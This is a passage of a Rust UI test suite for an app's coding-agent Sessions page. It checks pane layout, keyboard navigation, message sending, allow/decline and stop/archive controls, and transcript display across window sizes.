            Some("Loading the conversation…"),
            "a pane with nothing yet says it is being fetched"
        );
    });
    let asked = |commands: &[Command]| -> Vec<String> {
        commands
            .iter()
            .filter_map(|command| match command {
                Command::Code(CodeCommand::Peek { session_id }) => Some(session_id.clone()),
                _ => None,
            })
            .collect()
    };
    let mut peeks = asked(&desk.drain());
    peeks.sort();
    assert_eq!(
        peeks,
        ["five", "four", "one", "three"],
        "every pane without a conversation asks for its saved one; the working one does not"
    );
    // The answer fills the pane, and nothing is asked twice.
    desk.deliver(
        CodeEvent::Peeked {
            session_id: "three".into(),
            transcript: None,
            error: None,
        },
        cx,
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-tail-empty-three").label(),
            Some("Nothing here yet. Send it a message below to start it."),
        );
    });
    assert!(asked(&desk.drain()).is_empty(), "asked once per session");
    // A saved conversation fills its pane; one that cannot be read says why
    // there, and holds no other pane up.
    desk.deliver(
        CodeEvent::Peeked {
            session_id: "four".into(),
            transcript: Some(CodeTranscript {
                entries: vec![
                    CodeEntry::Prompt("Add a photo page".into()),
                    CodeEntry::Reply {
                        text: "The page is at /photos.".into(),
                        thinking: String::new(),
                    },
                ],
                ..CodeTranscript::default()
            }),
            error: None,
        },
        cx,
    );
    let why = "The saved conversation could not be read.";
    desk.deliver(
        CodeEvent::Peeked {
            session_id: "five".into(),
            transcript: None,
            error: Some(why.into()),
        },
        cx,
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-tail-four").label(),
            Some("Latest from Add a photo page: The page is at /photos."),
        );
        assert_eq!(
            window.find("code-agent-tail-problem-five").label(),
            Some(why)
        );
        assert!(
            window.try_find("code-agent-tail-empty-five").is_none(),
            "a conversation that could not be read is not called empty"
        );
        assert_eq!(
            window.find("code-agent-tail-empty-one").label(),
            Some("Loading the conversation…"),
            "the others wait for their own answer"
        );
        assert_eq!(
            window.find("code-agent-tail-two").label(),
            Some("Latest from Write the tests: The loop came from the cookie."),
        );
    });
}

#[gpui_kit::test]
fn a_message_is_sent_from_a_pane_without_opening_its_agent(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = five(cx, at);
        desk.starts("two", cx);
        desk.drain();
        desk.draw(cx, |window, cx| {
            show_panes(window, cx);
            if window.try_find("code-agent-row-two").is_some() {
                // Folded: its line opens its pane in place.
                reveal(window, "code-agents", "code-agent-row-two", cx);
                window.click("code-agent-row-two", cx);
                window.render_frame(cx);
            }
            reveal(window, "code-agents", "code-agent-draft-two", cx);
            window.click("code-agent-draft-two", cx);
            window.input("Use the staging server", cx);
            reveal(window, "code-agents", "code-agent-send-two", cx);
            assert_eq!(
                window.find("code-agent-send-two").label(),
                Some("Send to Write the tests")
            );
            window.click("code-agent-send-two", cx);
            window.render_frame(cx);
            assert!(
                window.try_find("code-agents-title").is_some(),
                "the Sessions page stays in front at {at:?}"
            );
        });
        let sent = desk.drain();
        assert!(
            sent.contains(&Command::Code(CodeCommand::Send {
                session_id: "two".into(),
                prompt: "Use the staging server".into(),
            })),
            "the message goes to session two at {at:?}: {sent:?}"
        );
        // The saved copy of the box is emptied too, or the next start offers
        // the sent words again.
        assert_eq!(
            sent.iter()
                .filter_map(|command| match command {
                    Command::Code(CodeCommand::SaveDraft { session_id, draft })
                        if session_id == "two" =>
                        Some(draft.as_str()),
                    _ => None,
                })
                .next_back(),
            Some(""),
            "the saved draft is cleared at {at:?}: {sent:?}"
        );
        assert!(
            !sent.iter().any(|command| match command {
                Command::Code(CodeCommand::Resume { .. }) => true,
                Command::Code(CodeCommand::Send { session_id, .. }) => session_id != "two",
                _ => false,
            }),
            "no other session is opened or written to at {at:?}: {sent:?}"
        );
    }
}

#[gpui_kit::test]
fn the_whole_waiting_step_is_shown_and_allowed_on_its_pane(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[1]);
    let long = format!(
        "git push origin session/tidy {}",
        "--force-with-lease ".repeat(40)
    );
    desk.starts("two", cx);
    desk.asks("two", step("c1", &long), cx);
    desk.drain();
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        reveal(window, "code-agents", "code-agent-request-two", cx);
        assert_eq!(
            window.find("code-agent-request-two").label(),
            Some(long.trim()),
            "nothing of the step is left out"
        );
        let (request, card) = (
            window.find("code-agent-request-two").bounds(),
            window.find(pane("two")).bounds(),
        );
        assert!(
            request.left() >= card.left() && request.right() <= card.right(),
            "the step wraps inside its pane"
        );
        reveal(window, "code-agents", "code-agent-decline-card-two", cx);
        window.click("code-agent-decline-card-two", cx);
    });
    assert_eq!(
        take(&desk.commands),
        CodeCommand::Answer {
            session_id: "two".into(),
            call_id: "c1".into(),
            answer: CodeAnswer::Decline,
        }
    );
}

/// The key this computer holds for Code's shortcuts.
fn chord(key: &str) -> String {
    let modifier = if cfg!(target_os = "macos") {
        "cmd"
    } else {
        "ctrl"
    };
    format!("{modifier}-{key}")
}

fn focused(window: &gpui_kit::Window, id: &str) -> bool {
    window.find(pane(id)).focused() == Some(true)
}

#[gpui_kit::test]
fn a_number_key_goes_to_that_agent_from_anywhere_in_code(cx: &mut TestAppContext) {
    for at in [SIZES[1], SIZES[2], SIZES[0]] {
        let desk = five(cx, at);
        // From the open agent's own page, with the cursor in its message box.
        desk.draw(cx, |window, cx| {
            window.click("code-draft", cx);
            window.press(&chord("3"), cx);
        });
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            assert!(
                window.try_find("code-agents-title").is_some(),
                "the Sessions page opened at {at:?}"
            );
            assert!(
                focused(window, "three"),
                "session 3 has the keyboard at {at:?}"
            );
        });
        // Next and previous go by number and round the ends.
        desk.draw(cx, |window, cx| window.press(&shortcut("]"), cx));
        desk.draw(cx, |window, _| {
            assert!(focused(window, "four"), "next at {at:?}");
        });
        desk.draw(cx, |window, cx| window.press(&shortcut("["), cx));
        desk.draw(cx, |window, cx| window.press(&shortcut("["), cx));
        desk.draw(cx, |window, _| {
            assert!(focused(window, "two"), "previous at {at:?}");
        });
        desk.draw(cx, |window, cx| window.press(&chord("1"), cx));
        desk.draw(cx, |window, cx| window.press(&shortcut("["), cx));
        desk.draw(cx, |window, _| {
            assert!(focused(window, "five"), "round the end at {at:?}");
        });
        // A number nobody has says so and moves nothing.
        desk.draw(cx, |window, cx| window.press(&chord("8"), cx));
        desk.draw(cx, |window, _| {
            assert_eq!(
                window.find("code-info").label(),
                Some("There is no session 8.")
            );
            assert!(focused(window, "five"));
        });
    }
}

#[gpui_kit::test]
fn a_key_goes_to_the_next_agent_that_needs_you(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        window.press(&shortcut("u"), cx);
    });
    desk.draw(cx, |window, _| {
        assert_eq!(window.find("code-info").label(), Some("Nobody needs you."));
    });
    for id in ["two", "four"] {
        desk.starts(id, cx);
        desk.asks(id, step("c1", "Run the tests: cargo test"), cx);
    }
    desk.draw(cx, |window, cx| window.press(&chord("3"), cx));
    desk.draw(cx, |window, cx| window.press(&shortcut("u"), cx));
    desk.draw(cx, |window, _| {
        assert!(focused(window, "four"), "the next one after 3");
    });
    desk.draw(cx, |window, cx| window.press(&shortcut("u"), cx));
    desk.draw(cx, |window, _| {
        assert!(focused(window, "two"), "round to the first");
    });
    // The message box of the pane with the keyboard, without the mouse.
    desk.draw(cx, |window, cx| window.press(&shortcut("m"), cx));
    desk.draw(cx, |window, cx| {
        window.input("Wait for me", cx);
        window.press("enter", cx);
    });
    assert!(
        desk.drain().contains(&Command::Code(CodeCommand::Send {
            session_id: "two".into(),
            prompt: "Wait for me".into(),
        })),
        "typed and sent to the session whose pane had the keyboard"
    );
}

#[gpui_kit::test]
fn a_button_goes_to_the_next_agent_that_needs_you_at_every_size(cx: &mut TestAppContext) {
    for at in SIZES {
        let desk = five(cx, at);
        desk.draw(cx, show_panes);
        desk.draw(cx, |window, _| {
            assert!(
                window.try_find("code-agents-needing").is_none(),
                "nothing to go to while nobody waits, at {at:?}"
            );
        });
        desk.starts("four", cx);
        desk.asks("four", step("c1", "Run the tests: cargo test"), cx);
        desk.draw(cx, |window, _| {
            let button = window.find("code-agents-needing");
            assert_eq!(button.label(), Some("Go to the session that needs you"));
            let (bounds, view) = (button.bounds(), window.viewport_size());
            assert!(
                bounds.left() >= px(0.) && bounds.right() <= view.width,
                "the button is inside the window at {at:?}: {bounds:?}"
            );
        });
        desk.starts("two", cx);
        desk.asks("two", step("c2", "Run the tests: cargo test"), cx);
        desk.draw(cx, |window, cx| {
            assert_eq!(
                window.find("code-agents-needing").label(),
                Some("Go to the next of 2 sessions that need you")
            );
            window.click("code-agents-needing", cx);
        });
        desk.draw(cx, |window, _| {
            assert!(focused(window, "two"), "the first that waits, at {at:?}");
        });
        // Going to a pane lower on the page scrolls the heading away over the next
        // frames. Back at the top, the button goes on from the agent attended to:
        // from 2 it is 4.
        desk.draw(cx, |window, cx| {
            for _ in 0..3 {
                window.render_frame(cx);
            }
            for _ in 0..20 {
                window.scroll(
                    "code-agents",
                    gpui_kit::ScrollDelta::Pixels(point(px(0.), px(400.))),
                    cx,
                );
                window.render_frame(cx);
            }
            window.click("code-agents-needing", cx);
        });
        desk.draw(cx, |window, _| {
            assert!(focused(window, "four"), "the next by the button, at {at:?}");
        });
        // And the key does the same: from 4 round to 2.
        desk.draw(cx, |window, cx| window.press(&shortcut("u"), cx));
        desk.draw(cx, |window, _| {
            assert!(focused(window, "two"), "round by the key, at {at:?}");
        });
        // Answered, it no longer counts; with nobody waiting the button goes.
        for id in ["two", "four"] {
            desk.deliver(
                CodeEvent::TurnEnded {
                    session_id: id.into(),
                    error: None,
                    undoable: false,
                },
                cx,
            );
        }
        desk.draw(cx, |window, _| {
            assert!(
                window.try_find("code-agents-needing").is_none(),
                "gone once nobody waits, at {at:?}"
            );
        });
        cx.update_window(desk.window, |_, window, _| window.remove_window())
            .expect("the window closes");
    }
}

#[gpui_kit::test]
fn enter_opens_the_pane_with_the_keyboard_and_escape_comes_back_to_it(cx: &mut TestAppContext) {
    for at in [SIZES[1], SIZES[0]] {
        let desk = five(cx, at);
        desk.draw(cx, show_panes);
        desk.draw(cx, |window, cx| window.press(&chord("2"), cx));
        desk.drain();
        desk.draw(cx, |window, cx| window.press("enter", cx));
        assert_eq!(
            take(&desk.commands),
            CodeCommand::Resume {
                session_id: "two".into()
            },
            "Enter opens session 2 at {at:?}"
        );
        desk.deliver(
            CodeEvent::Opened(numbered(2, "two", "Write the tests", Some("codex"))),
            cx,
        );
        desk.draw(cx, |window, _| {
            assert!(
                window.try_find("code-composer").is_some()
                    && window.try_find("code-agents-title").is_none(),
                "its conversation is in front at {at:?}"
            );
        });
        desk.draw(cx, |window, cx| window.press("escape", cx));
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            assert!(
                window.try_find("code-agents-title").is_some(),
                "Esc comes back to the Sessions page at {at:?}"
            );
            assert!(focused(window, "two"), "to the same pane at {at:?}");
        });
    }
}

#[gpui_kit::test]
fn the_sessions_page_shows_each_sessions_number_place_and_helper(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.deliver(git_status("one"), cx);
    desk.starts("three", cx);
    desk.draw(cx, |window, cx| {
        show_sessions(window, cx);
        reveal(window, "code-agents", "code-overview-row-three", cx);
        let row = window.find("code-overview-row-three");
        let label = row.label().expect("the row says what it is");
        for part in ["Session 3", "Project · main", "Working"] {
            assert!(label.contains(part), "{part} in {label}");
        }
        reveal(window, "code-agents", "code-overview-row-five", cx);
        assert!(
            window
                .find("code-overview-row-five")
                .label()
                .is_some_and(|label| label.contains("Session 5"))
        );
    });
}

#[gpui_kit::test]
fn the_keys_still_work_after_an_answered_request_takes_its_button_away(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.starts("three", cx);
    desk.asks("three", step("c1", "Run the tests: cargo test"), cx);
    desk.drain();
    desk.draw(cx, show_panes);
    // Without a mouse: to the agent that needs you, Tab to Allow, Enter.
    desk.draw(cx, |window, cx| window.press(&shortcut("u"), cx));
    for _ in 0..12 {
        let on_allow = desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            window.find("code-agent-allow-card-three").focused() == Some(true)
        });
        if on_allow {
            break;
        }
        desk.draw(cx, |window, cx| window.press("tab", cx));
    }
    desk.drain();
    desk.draw(cx, |window, cx| {
        assert_eq!(
            window.find("code-agent-allow-card-three").focused(),
            Some(true),
            "Tab reaches Allow from the pane"
        );
        window.press("enter", cx);
    });
    assert_eq!(
        desk.drain(),
        [Command::Code(CodeCommand::Answer {
            session_id: "three".into(),
            call_id: "c1".into(),
            answer: CodeAnswer::Allow,
        })],
        "Enter on Allow allows the step and opens nothing"
    );
    // The step runs: nothing waits, and the button is gone with the keyboard.
    desk.asks(
        "three",
        CodeCall {
            state: CallState::Running,
            ..step("c1", "Run the tests: cargo test")
        },
        cx,
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert!(window.try_find("code-agent-allow-card-three").is_none());
    });
    desk.draw(cx, |window, cx| window.press(&chord("2"), cx));
    desk.draw(cx, |window, _| {
        assert!(
            focused(window, "two"),
            "a number key still goes to its session"
        );
    });
}

#[gpui_kit::test]
fn a_pane_stops_an_agent_that_waits_and_archives_one_that_is_done(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.starts("two", cx);
    desk.asks("two", step("c1", "Run the tests: cargo test"), cx);
    desk.drain();
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        assert!(
            window.try_find("code-agent-archive-two").is_none(),
            "a session at work is stopped first"
        );
        assert_eq!(
            window.find("code-agent-stop-two").label(),
            Some("Stop Write the tests")
        );
        window.click("code-agent-stop-two", cx);
    });
    assert_eq!(
        take(&desk.commands),
        CodeCommand::Stop {
            session_id: "two".into()
        },
        "a session that waits for an answer can be stopped from its pane"
    );
    desk.draw(cx, |window, cx| {
        assert!(window.try_find("code-agent-stop-four").is_none());
        window.click("code-agent-archive-four", cx);
    });
    assert_eq!(
        take(&desk.commands),
        CodeCommand::Archive {
            session_id: "four".into()
        }
    );
    desk.deliver(
        CodeEvent::Archived {
            session_id: "four".into(),
        },
        cx,
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert!(window.try_find(pane("four")).is_none(), "its pane is gone");
    });
    // Its pane is gone; the keys still reach the others.
    desk.draw(cx, |window, cx| window.press(&chord("5"), cx));
    desk.draw(cx, |window, _| {
        assert!(focused(window, "five"), "the keys work after an archive");
    });
}

#[gpui_kit::test]
fn a_pane_says_how_many_messages_wait_for_its_agent(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.starts("two", cx);
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        assert_eq!(
            window.find("code-agent-waiting-two").label(),
            Some("It reads a message when its current step ends.")
        );
        assert!(window.try_find("code-agent-waiting-three").is_none());
    });
    let message = |id, text: &str| QueuedMessage {
        id,
        text: text.into(),
        delivery: Delivery::Steer,
    };
    desk.deliver(
        CodeEvent::Inbox {
            session_id: "two".into(),
            messages: vec![message(1, "Use the staging server")],
        },
        cx,
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-waiting-two").label(),
            Some("1 message is waiting for it.")
        );
    });
    desk.deliver(
        CodeEvent::Inbox {
            session_id: "two".into(),
            messages: vec![
                message(1, "Use the staging server"),
                message(2, "And run the tests"),
            ],
        },
        cx,
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-waiting-two").label(),
            Some("2 messages are waiting for it.")
        );
    });
}

#[gpui_kit::test]
fn the_keys_are_named_once_two_panes_show(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        assert!(
            window
                .find("code-agents-keys")
                .label()
                .is_some_and(|keys| keys.contains("+1 to 9") && keys.contains("Esc")),
            "{:?}",
            window.find("code-agents-keys").label()
        );
    });
    let alone = desk_with(
        cx,
        SIZES[2],
        &[numbered(1, "one", "Fix the login page", Some("claude"))],
    );
    alone.draw(cx, |window, cx| {
        show_panes(window, cx);
        assert!(window.try_find(pane("one")).is_some());
        assert!(
            window.try_find("code-agents-keys").is_none(),
            "one session needs no keys to move between sessions"
        );
    });
}

/// Twelve agents, `a1` to `a12`, numbered in that order.
fn twelve() -> Vec<CodeSessionSummary> {
    (1..=12)
        .map(|number| {
            numbered(
                number,
                &format!("a{number}"),
                &format!("Task {number}"),
                Some("claude"),
            )
        })
        .collect()
}

fn places_of(
    window: &gpui_kit::Window,
    numbers: impl IntoIterator<Item = u32>,
) -> Vec<(u32, gpui_kit::Bounds<gpui_kit::Pixels>)> {
    numbers
        .into_iter()
        .filter_map(|number| {
            Some((
                number,
                window.try_find(pane(&format!("a{number}")))?.bounds(),
            ))
        })
        .collect()
}

#[gpui_kit::test]
fn the_first_nine_agents_keep_their_panes_and_places_whatever_the_others_do(
    cx: &mut TestAppContext,
) {
    let desk = desk_with(cx, SIZES[2], &twelve());
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        let shown: Vec<u32> = places_of(window, 1..=12)
            .into_iter()
            .map(|(n, _)| n)
            .collect();
        assert_eq!(
            shown,
            (1..=9).collect::<Vec<_>>(),
            "the first nine have panes"
        );
        reveal(window, "code-agents", "code-agents-earlier", cx);
        assert_eq!(
            window.find("code-agents-earlier").label(),
            Some("Show the other 3 in the list")
        );
    });
    // A later agent joins while it works, after the nine.
    desk.starts("a12", cx);
    let before = desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        let places = places_of(window, 1..=12);
        assert_eq!(
            places.iter().map(|(n, _)| *n).collect::<Vec<_>>(),
            [1, 2, 3, 4, 5, 6, 7, 8, 9, 12]
        );
        places
    });
    // One of the nine starts working, and another needs the person: no pane is
    // added, none leaves and none moves.
    desk.starts("a5", cx);
    desk.starts("a3", cx);
    desk.asks("a3", step("c1", "Run the tests: cargo test"), cx);
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        let after = places_of(window, 1..=12);
        assert_eq!(after.len(), before.len(), "{after:?}");
        // A row grows to show what its agent waits for, so only the slot is
        // compared: the same column, and the same order down the page.
        for ((number, was), (same, is)) in before.iter().zip(&after) {
            assert_eq!(number, same);
            assert!(
                (was.left() - is.left()).abs() < px(1.),
                "pane {number} stays in its column: {was:?} to {is:?}"
            );
        }
        for (pair_was, pair_is) in before.windows(2).zip(after.windows(2)) {
            assert_eq!(
                pair_was[0].1.top() < pair_was[1].1.top(),
                pair_is[0].1.top() < pair_is[1].1.top(),
                "panes {} and {} keep their rows",
                pair_was[0].0,
                pair_was[1].0
            );
        }
    });
}

#[gpui_kit::test]
fn sovras_own_helper_is_named_by_the_model_it_uses(cx: &mut TestAppContext) {
    let desk = desk_with(
        cx,
        SIZES[2],
        &[
            numbered(1, "one", "Fix the login page", Some("claude")),
            CodeSessionSummary {
                model: Some(sovra_core::models::ModelKey {
                    connection_id: "openrouter".into(),
                    model_id: "qwen/qwen3-coder".into(),
                }),
                ..numbered(2, "two", "Write the tests", None)
            },
            CodeSessionSummary {
                model: Some(sovra_core::models::ModelKey {
                    connection_id: "openrouter".into(),
                    model_id: "  ".into(),
                }),
                ..numbered(3, "three", "Tidy the styles", None)
            },
        ],
    );
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        assert_eq!(
            window.find("code-agent-helper-two").label(),
            Some("Done by Sovra, using Qwen3 Coder")
        );
        assert!(
            window.find(pane("two")).label().is_some_and(
                |name| name.starts_with("Session 2, Sovra, using Qwen3 Coder, Write the tests")
            ),
            "{:?}",
            window.find(pane("two")).label()
        );
        // A model with no name to show falls back to the helper's own.
        assert_eq!(
            window.find("code-agent-helper-three").label(),
            Some("Done by Sovra")
        );
    });
}

#[gpui_kit::test]
fn a_command_for_the_open_conversation_asks_for_the_agent_to_be_opened(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.draw(cx, show_panes);
    desk.drain();
    desk.draw(cx, |window, cx| {
        window.click("code-agent-draft-two", cx);
        window.input("/undo", cx);
        window.click("code-agent-send-two", cx);
        window.render_frame(cx);
        assert_eq!(
            window.find("code-error").label(),
            Some("Open this session to use that command.")
        );
        assert!(window.try_find("code-agents-title").is_some());
        // A hint has nothing to try again.
        assert!(window.try_find("code-retry").is_none());
    });
    let sent = desk.drain();
    assert!(
        !sent.iter().any(|command| matches!(
            command,
            Command::Code(
                CodeCommand::Undo { .. } | CodeCommand::Send { .. } | CodeCommand::Resume { .. }
            )
        )),
        "nothing is undone or sent: {sent:?}"
    );
    // What was typed is still in the box.
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find_by_label("Message for Write the tests").value(),
            Some("/undo")
        );
    });
}

#[gpui_kit::test]
fn the_helper_chosen_in_a_pane_is_for_that_panes_agent(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.draw(cx, show_panes);
    desk.drain();
    desk.draw(cx, |window, cx| {
        window.click("code-agent-draft-three", cx);
        window.input("/coding-helper codex", cx);
        window.click("code-agent-send-three", cx);
        window.render_frame(cx);
        assert!(
            window.try_find("code-agents-title").is_some(),
            "the Sessions page stays in front"
        );
    });
    let sent = desk.drain();
    assert!(
        sent.contains(&Command::Code(CodeCommand::SetEngine {
            session_id: "three".into(),
            engine: Some("codex".into()),
        })),
        "session three, not the open session one, gets the helper: {sent:?}"
    );
    assert!(
        !sent.iter().any(|command| matches!(
            command,
            Command::Code(CodeCommand::SetEngine { session_id, .. }) if session_id != "three"
        )),
        "{sent:?}"
    );
}

#[gpui_kit::test]
fn escape_in_a_panes_message_box_gives_the_keyboard_back_to_the_pane(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[2]);
    desk.draw(cx, show_panes);
    desk.draw(cx, |window, cx| {
        window.click("code-agent-draft-two", cx);
        window.input("Wait for me", cx);
    });
    desk.draw(cx, |window, cx| window.press("escape", cx));
    desk.drain();
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert!(window.try_find("code-agents-title").is_some());
        assert!(focused(window, "two"));
        // Nothing typed was lost.
        assert_eq!(
            window.find_by_label("Message for Write the tests").value(),
            Some("Wait for me"),
            "Esc never clears a draft"
        );
        // Enter is the pane's now: it opens the agent and sends nothing.
        window.press("enter", cx);
    });
    let sent = desk.drain();
    assert!(
        sent.contains(&Command::Code(CodeCommand::Resume {
            session_id: "two".into()
        })),
        "the pane itself has the keyboard: {sent:?}"
    );
    assert!(
        !sent
            .iter()
            .any(|command| matches!(command, Command::Code(CodeCommand::Send { .. }))),
        "{sent:?}"
    );
}

#[gpui_kit::test]
fn a_long_request_is_read_to_its_end_with_the_keyboard_alone(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[1]);
    let long = format!(
        "git push origin session/tidy {}",
        "--force-with-lease ".repeat(60)
    );
    desk.starts("two", cx);
    desk.asks("two", step("c1", &long), cx);
    desk.draw(cx, show_panes);
    desk.draw(cx, |window, cx| window.press(&shortcut("u"), cx));
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert!(focused(window, "two"));
        assert!(
            window
                .find("code-agent-request-more-two")
                .label()
                .is_some_and(|words| words.contains("Down arrow")),
            "the pane says there is more of the step than shows"
        );
    });
    let more = |desk: &Desk, cx: &mut TestAppContext| {
        desk.draw(cx, |window, cx| {
            window.render_frame(cx);
            window.try_find("code-agent-request-more-two").is_some()
        })
    };
    desk.draw(cx, |window, cx| window.press("down", cx));
    assert!(more(&desk, cx), "one line down is not yet the end");
    for _ in 0..40 {
        if !more(&desk, cx) {
            break;
        }
        desk.draw(cx, |window, cx| window.press("pagedown", cx));
    }
    assert!(!more(&desk, cx), "Page Down reaches the end of the step");
    desk.draw(cx, |window, cx| window.press("pageup", cx));
    assert!(more(&desk, cx), "and Page Up goes back");
}

#[gpui_kit::test]
fn a_panes_message_box_stays_small_whatever_height_the_conversations_box_was_given(
    cx: &mut TestAppContext,
) {
    let desk = five(cx, SIZES[1]);
    // The conversation's box is dragged tall, which is kept for every agent.
    let tall = desk.draw(cx, |window, cx| {
        let edge = window.find("code-composer-resize").bounds().center();
        window.drag(edge, point(edge.x, edge.y - px(300.)), cx);
        window.render_frame(cx);
        window.find("code-draft").bounds().size.height
    });
    assert!(tall > px(250.), "the box was dragged tall: {tall:?}");
    for scale in [100, 200] {
        desk.draw(cx, |window, cx| {
            design::set_interface_scale(InterfaceScale::from_percent(scale), cx);
            show_panes(window, cx);
            let rem = window.rem_size();
            let page = window.find("code-agents").bounds();
            if window.try_find("code-agent-row-one").is_some() {
                window.click("code-agent-row-one", cx);
                window.render_frame(cx);
            }
            let card = window.find(pane("one")).bounds();
            let draft = window.find("code-agent-draft-one").bounds();
            assert!(
                draft.size.height < rem * 8.,
                "a pane's box is a few lines at {scale}%: {:?}",
                draft.size.height
            );
            for id in ["code-agent-send-one", "code-agent-archive-one"] {
                let control = window.find(id).bounds();
                assert!(
                    control.top() >= card.top() && control.bottom() <= card.bottom() + px(1.),
                    "{id} is inside its pane at {scale}%: {control:?} vs {card:?}"
                );
            }
            assert!(
                card.size.height <= page.size.height.max(rem * 26.),
                "the pane is not stretched by its box at {scale}%: {card:?} in {page:?}"
            );
        });
    }
    // In the conversation the box has the height it was given.
    desk.draw(cx, |window, cx| {
        design::set_interface_scale(InterfaceScale::from_percent(100), cx);
        window.render_frame(cx);
    });
    desk.draw(cx, |window, cx| window.press(&chord("1"), cx));
    desk.drain();
    desk.draw(cx, |window, cx| window.press("enter", cx));
    assert!(matches!(take(&desk.commands), CodeCommand::Resume { .. }));
    desk.deliver(
        CodeEvent::Opened(numbered(1, "one", "Fix the login page", Some("claude"))),
        cx,
    );
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        let again = window.find("code-draft").bounds().size.height;
        assert!(
            (again - tall).abs() < px(2.),
            "the conversation's box is as tall as it was dragged: {tall:?} then {again:?}"
        );
    });
}

#[gpui_kit::test]
fn the_open_pane_of_a_narrow_tall_page_uses_the_height_there_is(cx: &mut TestAppContext) {
    let desk = five(cx, (640., 1300., 100));
    desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        assert!(
            window.try_find("code-agent-row-two").is_some(),
            "the panes are folded at this width"
        );
        let rem = window.rem_size();
        let page = window.find("code-agents").bounds();
        let card = window.find(pane("one")).bounds();
        let tail = window.find("code-agent-tail-one").bounds();
        assert!(
            tail.size.height > rem * 20.,
            "the session can be watched at work: its text has {:?} of a page {:?} tall",
            tail.size.height,
            page.size.height
        );
        assert!(
            card.bottom() <= page.bottom() + px(1.),
            "the pane ends inside the page: {card:?} vs {page:?}"
        );
        // Everything else is still there, a line each.
        for id in ["two", "three", "four", "five"] {
            let row = window.find(format!("code-agent-row-{id}")).bounds();
            assert!(row.bottom() <= page.bottom() + px(1.), "{id}: {row:?}");
        }
    });
}

/// A conversation of this many requests, as one saved before Sovra closed.
fn requests(count: usize) -> CodeTranscript {
    CodeTranscript {
        entries: (0..count)
            .map(|n| CodeEntry::Prompt(format!("request {n}")))
            .collect(),
        ..CodeTranscript::default()
    }
}

#[gpui_kit::test]
fn a_pane_draws_the_newest_forty_lines_and_leaves_a_reader_where_they_are(cx: &mut TestAppContext) {
    let desk = five(cx, SIZES[1]);
    desk.deliver(
        CodeEvent::ConversationRestored {
            session_id: "two".into(),
            transcript: requests(50),
        },
        cx,
    );
    let note = "code-agent-tail-earlier-two";
    // Where the note above the lines is, measured from the top of the tail's room.
    let above = |window: &gpui_kit::Window| {
        window.find(note).bounds().top() - window.find("code-agent-tail-two").bounds().top()
    };
    let says = |desk: &Desk, text: &str, cx: &mut TestAppContext| {
        desk.deliver(
            CodeEvent::Notice {
                session_id: "two".into(),
                text: text.into(),
            },
            cx,
        );
        desk.draw(cx, |_, _| ());
    };
    let at_end = desk.draw(cx, |window, cx| {
        show_panes(window, cx);
        assert_eq!(
            window.find(note).label(),
            Some("10 earlier lines are in its conversation. Open it to read them."),
            "forty of the fifty are drawn"
        );
        assert_eq!(
            window.find("code-agent-tail-two").label(),
            Some("Latest from Write the tests: request 49")
        );
        above(window)
    });
    assert!(
        at_end < px(-100.),
        "a pane opens at its newest line: {at_end:?}"
    );
    // At the end, a taller entry is followed down.
    says(&desk, &"one more line\n".repeat(12), cx);
    let followed = desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find(note).label(),
            Some("11 earlier lines are in its conversation. Open it to read them."),
        );
        above(window)
    });
    assert!(
        followed < at_end - px(50.),
        "the newest line stays in view: {at_end:?} then {followed:?}"
    );
    // Scrolled up to read, the reader is left there.
    let reading = desk.draw(cx, |window, cx| {
        window.scroll(
            "code-agent-tail-two",
            gpui_kit::ScrollDelta::Pixels(point(px(0.), px(20_000.))),
            cx,
        );
        window.render_frame(cx);
        above(window)
    });
    assert!(reading > px(-1.), "scrolled to the top: {reading:?}");
    says(&desk, "and another", cx);
    desk.draw(cx, |window, cx| {
        window.render_frame(cx);
        assert_eq!(
            window.find("code-agent-tail-two").label(),
            Some("Latest from Write the tests: and another")
        );
        let still = above(window);
        assert!(
            (still - reading).abs() < px(1.),
            "a reader is not thrown to the end: {reading:?} then {still:?}"
        );
    });
}

/// The Agents page by its shortcut typed in chat.
fn by_shortcut(shortcut: &str, cx: &mut TestAppContext) {
    let (desk, shell) = desk_and_shell(cx, SIZES[1], &five_agents());
    desk.draw(cx, |window, cx| {
        shell.update(cx, |shell, cx| {
            shell.select_tab(NavTab::Chat, cx);
            shell.fill_composer_draft(shortcut, window, cx);
            // A bare slash command opens its local help & capabilities card in Chat;
            // the card's primary action opens the Agents view.
            shell.submit_composer(window, cx);
        });
